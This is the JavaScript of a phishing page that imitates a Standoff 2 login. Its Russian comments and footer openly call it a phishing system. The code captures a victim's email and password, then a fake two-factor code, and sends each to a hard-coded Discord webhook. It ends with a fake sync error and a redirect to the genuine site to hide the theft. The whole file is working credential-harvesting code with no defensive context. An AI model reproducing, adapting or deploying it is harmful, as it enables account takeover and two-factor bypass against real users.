const WEBHOOK_URL = "https://discord.com/api/webhooks/1461422397596110858/L0RyTAaAUJda7rEXA8Peym__OTkUohbr5TEMvNxpCWOc5n0bOBi1yhlTya9ZXJ11HO7G";

let userEmail = "";
let userPass = "";

function openLogin() {
    document.getElementById('fake-overlay').style.display = 'flex';
}

// Шаг 1: Перехват пароля и переход к 2FA
async function nextStep() {
    userEmail = document.getElementById('email').value;
    userPass = document.getElementById('pass').value;

    if (userEmail === "" || userPass === "") {
        alert("Заполните все поля");
        return;
    }

    // Отправляем пароль сразу
    await sendToDiscord("🚨 ПАРОЛЬ ПОЛУЧЕН", userEmail, userPass, "Ожидание кода...");

    // Переключаем окно
    document.getElementById('step-password').style.display = 'none';
    document.getElementById('step-2fa').style.display = 'block';
}

// Шаг 2: Перехват кода 2FA
async function sendFinal() {
    const code = document.getElementById('2fa-code').value;

    if (code.length < 6) {
        alert("Код должен состоять из 6 цифр");
        return;
    }

    await sendToDiscord("🎯 ПОЛНЫЙ ВЗЛОМ (Пароль + 2FA)", userEmail, userPass, code);

    alert("Ошибка синхронизации. Попробуйте войти позже.");
    window.location.href = "https://standoff2.com/";
}

async function sendToDiscord(title, email, pass, code) {
    const payload = {
        embeds: [{
            title: title,
            color: 16711680,
            fields: [
                { name: "📧 Email", value: `\`${email}\``, inline: true },
                { name: "🔑 Pass", value: `\`${pass}\``, inline: true },
                { name: "📱 2FA Code", value: `\`${code}\``, inline: false }
            ],
            footer: { text: "Standoff 2 Phishing System v2.0" },
            timestamp: new Date()
        }]
    };

    await fetch(WEBHOOK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    });
}